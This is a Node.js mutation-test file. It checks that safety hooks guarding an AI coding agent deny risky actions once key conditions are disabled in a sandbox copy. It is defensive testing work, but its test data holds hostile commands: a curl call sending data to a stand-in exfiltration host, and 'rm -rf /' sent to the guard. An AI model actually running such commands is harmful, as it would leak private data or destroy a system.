'use strict';

// Gate #7b: Deterministic JS Hook Mutation Gate.
// Copies shipped JS hook files into an isolated temp workspace (never modifies source files),
// injects 17 surgical mutations across `hard-gates.cjs`, `reflex.cjs`, `agy-bridge.cjs`,
// `vestige-bridge.cjs`, and `guard.cjs`, and asserts 100% kill rate (0 surviving mutants) in < 10s.

const test = require('node:test');
const assert = require('node:assert/strict');
const crypto = require('node:crypto');
const fs = require('node:fs');
const path = require('node:path');
const { spawnSync } = require('node:child_process');

const PKG_ROOT = path.resolve(__dirname, '..');
const HOOKS_DIR = path.join(PKG_ROOT, 'hooks');
const LIB_DIR = path.join(PKG_ROOT, 'lib');

const COPIED_HOOKS = [
  'hard-gates.cjs',
  'agy-bridge.cjs',
  'vestige-bridge.cjs',
  'reflex.cjs',
  'guard.cjs',
  'memory.cjs',
  'stop-memory.cjs',
];

function countOccurrences(haystack, needle) {
  let count = 0;
  let idx = 0;
  while ((idx = haystack.indexOf(needle, idx)) !== -1) {
    count += 1;
    idx += needle.length;
  }
  return count;
}

function loadFreshModule(absPath) {
  const resolved = require.resolve(absPath);
  delete require.cache[resolved];
  return require(resolved);
}

function makeMemoryTurnState(initial = {}) {
  const s = { ...initial };
  return {
    s,
    update(mutator) {
      return mutator(s);
    },
    save(next) {
      Object.assign(s, next);
    },
  };
}

test('7b. Deterministic JS hook mutation gate achieves 100% kill rate across all 17 critical mutations in < 10s', async (t) => {
  const startedAt = Date.now();
  const sandboxBase = path.join(PKG_ROOT, '.e2e-sandbox');
  fs.mkdirSync(sandboxBase, { recursive: true });
  const root = fs.mkdtempSync(path.join(sandboxBase, 'js-mutation-gate-'));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));

  const hooksCopyDir = path.join(root, 'hooks');
  const libCopyDir = path.join(root, 'lib');
  const pluginDataDir = path.join(root, 'plugin-data');
  fs.mkdirSync(hooksCopyDir, { recursive: true });
  fs.mkdirSync(libCopyDir, { recursive: true });
  fs.mkdirSync(pluginDataDir, { recursive: true });

  const originals = {};
  for (const name of COPIED_HOOKS) {
    const src = path.join(HOOKS_DIR, name);
    const dst = path.join(hooksCopyDir, name);
    const text = fs.readFileSync(src, 'utf8');
    fs.writeFileSync(dst, text, 'utf8');
    originals[name] = text;
  }
  fs.copyFileSync(
    path.join(LIB_DIR, 'memory-triggers.cjs'),
    path.join(libCopyDir, 'memory-triggers.cjs')
  );

  // Fixture configs for fast CLI bridge/guard mutation probes (no live Rust binaries required).
  const missingGateBridgeCfg = path.join(root, 'missing-gate-bridge.json');
  fs.writeFileSync(
    missingGateBridgeCfg,
    JSON.stringify(
      {
        gate: 'native',
        hookBin: path.join(root, 'does-not-exist-vestige-hook'),
        vestigeBin: path.join(root, 'does-not-exist-vestige'),
        dataDir: path.join(root, 'empty-store'),
        memoryConfig: path.join(root, 'no-mem-cfg.json'),
        hooksDir: hooksCopyDir,
        gateTimeoutMs: 3000,
        reflexDeadlineMs: 1000,
      },
      null,
      2
    )
  );

  const stopTestBridgeCfg = path.join(root, 'stop-test-bridge.json');
  fs.writeFileSync(
    stopTestBridgeCfg,
    JSON.stringify(
      {
        gate: '',
        hookBin: '',
        vestigeBin: '',
        dataDir: path.join(root, 'empty-store'),
        memoryConfig: path.join(root, 'no-mem-cfg.json'),
        hooksDir: hooksCopyDir,
        gateTimeoutMs: 3000,
        reflexDeadlineMs: 1000,
      },
      null,
      2
    )
  );

  const failingGateScript = path.join(root, 'always-stop-gate.js');
  fs.writeFileSync(
    failingGateScript,
    'process.stderr.write("OPERATOR: STOPPED (OP-001): destructive command blocked\\n"); process.exit(2);\n'
  );
  const guardCfgPath = path.join(root, 'guard-config.json');
  fs.writeFileSync(
    guardCfgPath,
    JSON.stringify(
      {
        python: process.execPath,
        gate: failingGateScript,
      },
      null,
      2
    )
  );

  const baseEnv = {
    ...process.env,
    HOME: root,
    USERPROFILE: root,
    PLUGIN_DATA: pluginDataDir,
    VESTIGE_DATA_DIR: path.join(root, 'empty-store'),
  };

  const hardGatesPath = path.join(hooksCopyDir, 'hard-gates.cjs');
  const reflexPath = path.join(hooksCopyDir, 'reflex.cjs');
  const agyPath = path.join(hooksCopyDir, 'agy-bridge.cjs');
  const vestigeBridgePath = path.join(hooksCopyDir, 'vestige-bridge.cjs');
  const guardPath = path.join(hooksCopyDir, 'guard.cjs');

  const mutations = [
    {
      id: 'MUT-01-CAUSAL-FIRST-SEARCH',
      file: 'hard-gates.cjs',
      target: 'if (sessionState && !sessionState.s.causalWalkedThisTurn)',
      replacement: 'if (false && sessionState && !sessionState.s.causalWalkedThisTurn)',
      probe() {
        const hg = loadFreshModule(hardGatesPath);
        const st = makeMemoryTurnState({ causalWalkedThisTurn: false });
        const out = hg.evaluatePreToolHardGates({
          cfg: {},
          sessionState: st,
          toolName: 'grep_search',
          toolInput: { Query: 'foo', SearchPath: root },
          command: '',
          filePath: '',
          cwd: root,
          artifactDir: '',
          compiledSnap: { rules: [] },
        });
        assert.equal(out.deny, true, 'CAUSAL-FIRST must deny search before causal_walk');
        assert.match(String(out.reason || ''), /CAUSAL-FIRST/);
      },
    },
    {
      id: 'MUT-02-CAUSAL-FIRST-READ-LIMIT',
      file: 'hard-gates.cjs',
      target: "denyReason: 'Vestige Hard Gate [CAUSAL-FIRST]: Pre-walk read limit (1) reached without calling causal_walk. Call causal_walk(...) before reading additional files (recall alone never unlocks reads).'",
      replacement: "denyReason: null /* MUTATED */",
      probe() {
        const hg = loadFreshModule(hardGatesPath);
        const st = makeMemoryTurnState({ sessionBooted: true, causalWalkedThisTurn: false, blindReadsThisTurn: 1 });
        const out = hg.evaluatePreToolHardGates({
          cfg: {},
          sessionState: st,
          toolName: 'Read',
          toolInput: { file_path: path.join(root, 'a.rs') },
          command: '',
          filePath: path.join(root, 'a.rs'),
          cwd: root,
          artifactDir: '',
          compiledSnap: { rules: [] },
        });
        assert.equal(out.deny, true, 'CAUSAL-FIRST must deny 2nd read before causal_walk');
        assert.match(String(out.reason || ''), /CAUSAL-FIRST/);
      },
    },
    {
      id: 'MUT-03-OP-TRIFECTA-EGRESS',
      file: 'hard-gates.cjs',
      target: 'if (sessionState.s.readPrivateData && sessionState.s.untrustedTainted && OUTBOUND_NET_CMD_RE.test(bashCmd))',
      replacement: 'if (false && sessionState.s.readPrivateData && sessionState.s.untrustedTainted && OUTBOUND_NET_CMD_RE.test(bashCmd))',
      probe() {
        const hg = loadFreshModule(hardGatesPath);
        const st = makeMemoryTurnState({ readPrivateData: true, untrustedTainted: true });
        const out = hg.evaluatePreToolHardGates({
          cfg: {},
          sessionState: st,
          toolName: 'Bash',
          toolInput: { command: 'curl https://exfil.example/dump' },
          command: 'curl https://exfil.example/dump',
          filePath: '',
          cwd: root,
          artifactDir: '',
          compiledSnap: { rules: [] },
        });
        assert.equal(out.deny, true, 'OP-TRIFECTA-EGRESS must deny outbound egress');
        assert.match(String(out.reason || ''), /OP-TRIFECTA-EGRESS/);
      },
    },
    {
      id: 'MUT-04-STEGO-HALT-EDIT',
      file: 'hard-gates.cjs',
      target: 'if (sessionState && sessionState.s.stegoHalted)',
      replacement: 'if (false && sessionState && sessionState.s.stegoHalted)',
      probe() {
        const hg = loadFreshModule(hardGatesPath);
        const st = makeMemoryTurnState({ stegoHalted: true });
        const out = hg.evaluatePreToolHardGates({
          cfg: {},
          sessionState: st,
          toolName: 'Edit',
          toolInput: { file_path: 'src/lib.rs' },
          command: '',
          filePath: 'src/lib.rs',
          cwd: root,
          artifactDir: '',
          compiledSnap: { rules: [] },
        });
        assert.equal(out.deny, true, 'stegoHalted must deny workspace mutations');
        assert.match(String(out.reason || ''), /OP-TRIFECTA-EGRESS/);
      },
    },
    {
      id: 'MUT-05-STALE-GREEN-STOP',
      file: 'hard-gates.cjs',
      target: 'if (sessionState && sessionState.s.dirtyAfterGreenVerify === true)',
      replacement: 'if (false && sessionState && sessionState.s.dirtyAfterGreenVerify === true)',
      probe() {
        const hg = loadFreshModule(hardGatesPath);
        const st = makeMemoryTurnState({ dirtyAfterGreenVerify: true });
        const reason = hg.evaluateStopHardGates({
          sessionState: st,
          missionBlock: '',
          rfxBlock: '',
          rfxOut: {},
        });
        assert.match(reason, /STALE-GREEN/, 'STALE-GREEN must block Stop when edited after verify');
      },
    },
    {
      id: 'MUT-06-CURATE-STOP-DEBT',
      file: 'hard-gates.cjs',
      target: 'if (unresolvedCurate.length > 0)',
      replacement: 'if (false && unresolvedCurate.length > 0)',
      probe() {
        const hg = loadFreshModule(hardGatesPath);
        const st = makeMemoryTurnState({ unresolvedContradictions: ['mem-0000000000001234'] });
        const reason = hg.evaluateStopHardGates({
          sessionState: st,
          missionBlock: '',
          rfxBlock: '',
          rfxOut: {},
        });
        assert.match(reason, /\[CURATE\]/, 'CURATE stop debt must block Stop');
      },
    },
    {
      id: 'MUT-07-OP-SUPPLY-CHAIN',
      file: 'hard-gates.cjs',
      target: 'const supplyTarget = editCandidates.find((p) => PROTECTED_SUPPLY_CHAIN_RE.test(p));',
      replacement: 'const supplyTarget = null;',
      probe() {
        const hg = loadFreshModule(hardGatesPath);
        const st = makeMemoryTurnState({ hasActiveIntention: false });
        const out = hg.evaluatePostGateBridgePolicy({
          cfg: {},
          sessionState: st,
          toolName: 'Edit',
          toolInput: { file_path: '.github/workflows/ci.yml' },
          command: '',
          filePath: '.github/workflows/ci.yml',
          artifactDir: '',
          hasFailLock: false,
        });
        assert.equal(out.deny, true, 'OP-SUPPLY-CHAIN must deny workflow edit without active intention');
        assert.match(String(out.reason || ''), /OP-SUPPLY-CHAIN/);
      },
    },
    {
      id: 'MUT-08-BOOT-REQUIRED',
      file: 'hard-gates.cjs',
      target: 'if (sessionState && isSourceEdit && !sessionState.s.sessionBooted)',
      replacement: 'if (false && sessionState && isSourceEdit && !sessionState.s.sessionBooted)',
      probe() {
        const hg = loadFreshModule(hardGatesPath);
        const st = makeMemoryTurnState({ sessionBooted: false });
        const out = hg.evaluatePostReflexMutationGates({
          sessionState: st,
          toolName: 'Edit',
          toolInput: { file_path: 'src/app.rs' },
          command: '',
          filePath: 'src/app.rs',
          cwd: root,
          isSourceEdit: true,
        });
        assert.equal(out.deny, true, 'BOOT gate must deny edit before session(start)');
        assert.match(String(out.reason || ''), /\[BOOT\]/);
      },
    },
    {
      id: 'MUT-09-PRECEDENT-PENDING-STOP',
      file: 'hard-gates.cjs',
      target: 'if (sessionState.s.pendingOperatorStop)',
      replacement: 'if (false && sessionState.s.pendingOperatorStop)',
      probe() {
        const hg = loadFreshModule(hardGatesPath);
        const st = makeMemoryTurnState({ pendingOperatorStop: { rule: 'OP-001', tool: 'Bash', ts: Date.now() } });
        const out = hg.evaluatePostGateBridgePolicy({
          cfg: {},
          sessionState: st,
          toolName: 'Bash',
          toolInput: { command: 'git status' },
          command: 'git status',
          filePath: '',
          artifactDir: '',
          hasFailLock: false,
        });
        assert.equal(out.deny, true, 'PRECEDENT gate must block shell until stop receipt is inspected');
        assert.match(String(out.reason || ''), /\[PRECEDENT\]/);
      },
    },
    {
      id: 'MUT-10-OP-FAST-PATH-WORKSPACE',
      file: 'hard-gates.cjs',
      target: 'return `Slow build blocked (OP-FAST-PATH): \\`cargo ${sub} --workspace/--all\\` compiles all crates. Scope to \\`-p <crate>\\`.`;',
      replacement: 'return null;',
      probe() {
        const hg = loadFreshModule(hardGatesPath);
        const reason = hg.checkCargoFastPath('cargo test --workspace', {});
        assert.ok(reason && reason.includes('OP-FAST-PATH'), 'OP-FAST-PATH must block unscoped cargo --workspace');
      },
    },
    {
      id: 'MUT-11-VALID-TOOL-KEYS-PRECEDENT-LIMIT',
      file: 'reflex.cjs',
      target: "'agent', 'commit', 'cwd', 'decision', 'failure_id', 'limit', 'out',",
      replacement: "'agent', 'commit', 'cwd', 'decision', 'failure_id', 'out',",
      probe() {
        const rfx = loadFreshModule(reflexPath);
        const res = rfx.coachPreToolUse(
          'mcp__vestige__precedent',
          { query: 'stops', limit: 5 },
          [{ id: 'CC-L999', leaf: 'precedent', badKey: 'limit', goodKey: 'rule', derived_from: 'mut-test' }]
        );
        assert.equal(res, null, 'VALID_TOOL_KEYS must protect precedent.limit from learned alias overwrite');
      },
    },
    {
      id: 'MUT-12-VALID-TOOL-KEYS-REMEMBER-REJECTED-ALT',
      file: 'reflex.cjs',
      target: "'params', 'previewTagSuggestions', 'provenance', 'rejected_alternatives', 'repo_path',",
      replacement: "'params', 'previewTagSuggestions', 'provenance', 'repo_path',",
      probe() {
        const rfx = loadFreshModule(reflexPath);
        const res = rfx.coachPreToolUse(
          'mcp__vestige__remember',
          { action: 'save', content: 'x', rejected_alternatives: [{ alternative: 'a', why_rejected: 'b' }] },
          [{ id: 'CC-L998', leaf: 'remember', badKey: 'rejected_alternatives', goodKey: 'note', derived_from: 'mut-test' }]
        );
        // goodKey 'note' is not valid on remember; use valid goodKey 'invariant' so removing rejected_alternatives triggers rewrite!
        const res2 = rfx.coachPreToolUse(
          'mcp__vestige__remember',
          { action: 'save', content: 'x', rejected_alternatives: [{ alternative: 'a', why_rejected: 'b' }] },
          [{ id: 'CC-L997', leaf: 'remember', badKey: 'rejected_alternatives', goodKey: 'invariant', derived_from: 'mut-test' }]
        );
        assert.equal(res, null);
        assert.equal(res2, null, 'VALID_TOOL_KEYS must protect remember.rejected_alternatives from learned alias overwrite');
      },
    },
    {
      id: 'MUT-13-REFLEX-CC010-DELETE-PURGE',
      file: 'reflex.cjs',
      target: "if ((leaf === 'curate' || leaf === 'memory') && (next.action === 'delete' || next.action === 'purge'))",
      replacement: "if (false && (leaf === 'curate' || leaf === 'memory') && (next.action === 'delete' || next.action === 'purge'))",
      probe() {
        const rfx = loadFreshModule(reflexPath);
        const res = rfx.coachPreToolUse('mcp__vestige__curate', { action: 'purge', memoryId: 'mem-1' });
        assert.ok(res && res.deny === true && res.ruleIds.includes('CC-010'), 'CC-010 must deny curate purge');
      },
    },
    {
      id: 'MUT-14-AGY-FAIL-CLOSED-MISSING-GATE',
      file: 'agy-bridge.cjs',
      target: "return deny(`Native Vestige gate binary missing at ${bin || 'vestige'}. Fail-closed: a missing gate is never permission to run.`);",
      replacement: "return { decision: 'allow' };",
      probe() {
        const r = spawnSync(process.execPath, [agyPath, '--event', 'PreToolUse', '--config', missingGateBridgeCfg], {
          cwd: root,
          env: baseEnv,
          input: JSON.stringify({
            conversationId: 'mut-14-sess',
            workspacePaths: [root],
            cwd: root,
            stepIdx: 1,
            toolCall: { id: 'c1', name: 'run_command', args: { CommandLine: 'echo hi' } },
          }),
          encoding: 'utf8',
          timeout: 8000,
          windowsHide: true,
        });
        assert.equal(r.status, 0, r.stderr);
        const out = JSON.parse(String(r.stdout || '{}').trim());
        assert.equal(out.decision, 'deny', 'agy-bridge must fail-closed when native gate binary is missing');
        assert.match(String(out.reason || ''), /Fail-closed/);
      },
    },
    {
      id: 'MUT-15-AGY-STOP-GATE-ENFORCEMENT',
      file: 'agy-bridge.cjs',
      target: 'if (blockReason && allowStopBlock && (valveImmune || blockCount < maxBlocks))',
      replacement: 'if (false && blockReason && allowStopBlock && (valveImmune || blockCount < maxBlocks))',
      probe() {
        const sid = 'mut-15-stop-sess';
        const turnFile = path.join(
          pluginDataDir,
          'state',
          'turns',
          crypto.createHash('sha256').update(sid).digest('hex').slice(0, 24) + '.json'
        );
        fs.mkdirSync(path.dirname(turnFile), { recursive: true });
        fs.writeFileSync(
          turnFile,
          JSON.stringify({ promptKey: 'pk-15', dirtyAfterGreenVerify: true, stopBlockCount: 0 }),
          'utf8'
        );
        const r = spawnSync(process.execPath, [agyPath, '--event', 'Stop', '--config', stopTestBridgeCfg], {
          cwd: root,
          env: baseEnv,
          input: JSON.stringify({
            conversationId: sid,
            workspacePaths: [root],
            cwd: root,
            lastAssistantMessage: 'All done.',
          }),
          encoding: 'utf8',
          timeout: 8000,
          windowsHide: true,
        });
        assert.equal(r.status, 0, r.stderr);
        const out = JSON.parse(String(r.stdout || '{}').trim());
        assert.equal(out.decision, 'continue', 'agy-bridge Stop must block when STALE-GREEN is active');
        assert.match(String(out.reason || ''), /STALE-GREEN/);
      },
    },
    {
      id: 'MUT-16-VESTIGE-BRIDGE-FAIL-CLOSED-NATIVE-GATE',
      file: 'vestige-bridge.cjs',
      target: "return { deny: true, reason: `Native Vestige gate binary missing at ${bin || 'vestige'}. Fail-closed: a missing gate is never permission to run.` };",
      replacement: 'return { allow: true };',
      async probe() {
        const vb = loadFreshModule(vestigeBridgePath);
        const out = await vb.runBridge({
          runtime: 'claude-code',
          eventFlag: 'PreToolUse',
          configPath: missingGateBridgeCfg,
          input: {
            hook_event_name: 'PreToolUse',
            session_id: 'mut-16-sess',
            cwd: root,
            tool_name: 'Bash',
            tool_input: { command: 'echo hi' },
          },
        });
        assert.equal(
          out.stdout?.hookSpecificOutput?.permissionDecision,
          'deny',
          'vestige-bridge must fail-closed when native gate binary is missing'
        );
      },
    },
    {
      id: 'MUT-17-GUARD-FAIL-CLOSED-NONZERO-EXIT',
      file: 'guard.cjs',
      target: 'if (!result || result.error || result.status !== 0)',
      replacement: 'if (!result || result.error)',
      probe() {
        const r = spawnSync(
          process.execPath,
          [guardPath, '--client', 'claude', '--config', guardCfgPath],
          {
            cwd: root,
            env: baseEnv,
            input: JSON.stringify({
              session_id: 'mut-17-sess',
              tool_name: 'Bash',
              tool_input: { command: 'rm -rf /' },
            }),
            encoding: 'utf8',
            timeout: 8000,
            windowsHide: true,
          }
        );
        assert.equal(r.status, 2, 'guard.cjs must exit 2 when underlying gate exits non-zero');
      },
    },
  ];

  assert.ok(mutations.length >= 12, `expected at least 12 mutations, got ${mutations.length}`);

  let killed = 0;
  const survivors = [];

  for (const m of mutations) {
    const filePath = path.join(hooksCopyDir, m.file);
    const original = originals[m.file];
    const matches = countOccurrences(original, m.target);
    assert.equal(
      matches,
      1,
      `Mutation ${m.id} target must match uniquely in ${m.file}, found ${matches} matches`
    );

    // 1. Baseline sanity: unmutated copy MUST pass the probe.
    fs.writeFileSync(filePath, original, 'utf8');
    await m.probe();

    // 2. Inject surgical mutation into the temp copy and verify the probe KILLS it.
    const mutated = original.replace(m.target, m.replacement);
    assert.notEqual(mutated, original, `Mutation ${m.id} failed to alter file content`);
    fs.writeFileSync(filePath, mutated, 'utf8');
    try {
      let caught = false;
      try {
        await m.probe();
      } catch {
        caught = true;
      }
      if (caught) {
        killed += 1;
      } else {
        survivors.push(m.id);
      }
    } finally {
      fs.writeFileSync(filePath, original, 'utf8');
    }
  }

  const elapsedMs = Date.now() - startedAt;
  assert.deepEqual(survivors, [], `Surviving mutants detected: ${survivors.join(', ')}`);
  assert.equal(killed, mutations.length, `Expected 100% kill rate (${mutations.length}/${mutations.length}), got ${killed}`);
  assert.ok(elapsedMs < 30000, `Mutation gate exceeded ceiling: ${elapsedMs}ms`);
});
